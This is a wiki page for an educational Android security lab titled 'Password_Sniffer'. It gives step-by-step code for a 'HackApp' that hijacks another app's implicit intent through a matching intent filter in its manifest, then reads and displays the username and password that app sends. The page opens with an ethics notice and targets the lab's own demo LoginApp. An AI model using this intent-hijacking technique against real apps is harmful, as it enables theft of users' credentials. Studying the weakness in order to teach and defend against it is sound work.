# Welcome to the Password_Sniffer Wiki: Development of Stealth Password Sniffer for Android!
  
## Special Notice  
These labs are for educational purposes. Readers should perform gracefully based on hacking ethics and should not spread or utilize the code in these labs to harm other Android phone users to gain their own benefits. A more thorough specification of hacking ethics can be found [here](https://people.eecs.berkeley.edu/~bh/hackers.html) and [here](http://www.ieee.org/about/corporate/governance/p7-8.html). Please read them carefully.  

## Objective: Exploiting Android Intent Security  
In this lab, we will use a malicious Android application (hackapp) to demonstrate intent security problem on Android platform. The malicious Android application should obtain the intent information from LoginApp if the Show Activity method has same action name and other characteristics as the LoginApp. The following figure gives the basic idea of this security problem.  

![Intent app has Intent Filters in Show Activity](https://github.com/shivenchawla/Password_Sniffer/wiki/media/image1.jpg)  

 
## Activity Goal  
Use the Android application developed in Part1 (LoginApp) to demonstrate how hackers can obtain the data sent in other applications (through “Activities” in Android) 
 
 
## Tutorial 
### Pre-requisite  
Download the android project – “LoginApp” from [here](https://github.com/shivenchawla/Password_Sniffer) and import it in Android Studio.  

### Step1: Create a new android project  
a)	In “Android Studio”, start a new project and name it  `HackApp`  
![TutorialStep1a](https://github.com/shivenchawla/Password_Sniffer/wiki/media/tutorialstep1a.jpg)  

b)	Choose “Gingerbread” API, preferably  
![TutorialStep1b](https://github.com/shivenchawla/Password_Sniffer/wiki/media/tutorialstep1b.jpg)  

c) Select an empty activity  
![TutorialStep1c](https://github.com/shivenchawla/Password_Sniffer/wiki/media/tutorialstep1c.jpg)  


### Step2: Layout File 

a)	In the `Android` view, navigate to 'app → res → layout'  
![TutorialStep2a](https://github.com/shivenchawla/Password_Sniffer/wiki/media/tutorialstep2a.jpg)  

b)	Copy the following code in the `activity_main.xml` file:  

```xml
<?xml version="1.0" encoding="utf-8"?> 
<RelativeLayout 
	xmlns:android="http://schemas.android.com/apk/res/android"
	xmlns:tools="http://schemas.android.com/tools"
	android:layout_width="match_parent"
	android:layout_height="match_parent"  tools:context="com.example.hackapp.MainActivity"> 
		<TextView 
			android:layout_width="wrap_content"         android:layout_height="wrap_content"
			android:text="Hello World!" />
</RelativeLayout> 


### Step3: MainActivity File  
a) Copy the following code in the `MainActivity.java` file:  

```java  
package com.example.hackapp; 
 
import android.support.v7.app.AppCompatActivity; 
import android.os.Bundle; import android.widget.Toast; 
 
public class MainActivity extends AppCompatActivity { 
 
    @Override 
    protected void onCreate(Bundle savedInstanceState) { 
        super.onCreate(savedInstanceState);         setContentView(R.layout.activity_main);         Bundle bun = getIntent().getExtras(); 
        String result1 = bun.getString("Username"); 
        String result2 = bun.getString("Password"); 
 
        Toast.makeText(getBaseContext(), "username: 
"+result1+ "\npassword: "+result2, 
Toast.LENGTH_SHORT).show(); 
    } 
} 
```  

b) Your project should look like this after creating the new java files:  
![TutorialStep3b](https://github.com/shivenchawla/Password_Sniffer/wiki/media/tutorialstep3b.jpg)  


### Step4: Modifying the AndroidManifest.xml file  

a) Copy the following code in the `AndroidManifest.xml` file:  

```xml
<?xml version="1.0" encoding="utf-8"?> 
<manifest 
xmlns:android="http://schemas.android.com/apk/res/android"     package="com.example.hackapp"> 
    <application 
        android:allowBackup="true"         android:icon="@mipmap/ic_launcher"         android:label="@string/app_name"         android:supportsRtl="true"         android:theme="@style/AppTheme">         <activity android:name=".MainActivity"> 
            <intent-filter>                 <action 
android:name="com.example.loginapp.LoginActivity" /> 
 
                <category 
android:name="android.intent.category.DEFAULT" /> 
            </intent-filter> 
        </activity> 
    </application> 
</manifest> 
```   


## Demo:  
a) Run the `LoginApp`. Input the username and password and click Login.  
![Demo_a](https://github.com/shivenchawla/Password_Sniffer/wiki/media/demo_a.jpg)  

This should be the output of `LoginApp`:  
![Demo_b1](https://github.com/shivenchawla/Password_Sniffer/wiki/media/demo_b1.jpg)

`HackApp` gets activated and pops up. Here is what is shown in the 'HackApp`:  
![Demo_b2](https://github.com/shivenchawla/Password_Sniffer/wiki/media/demo_b2.jpg)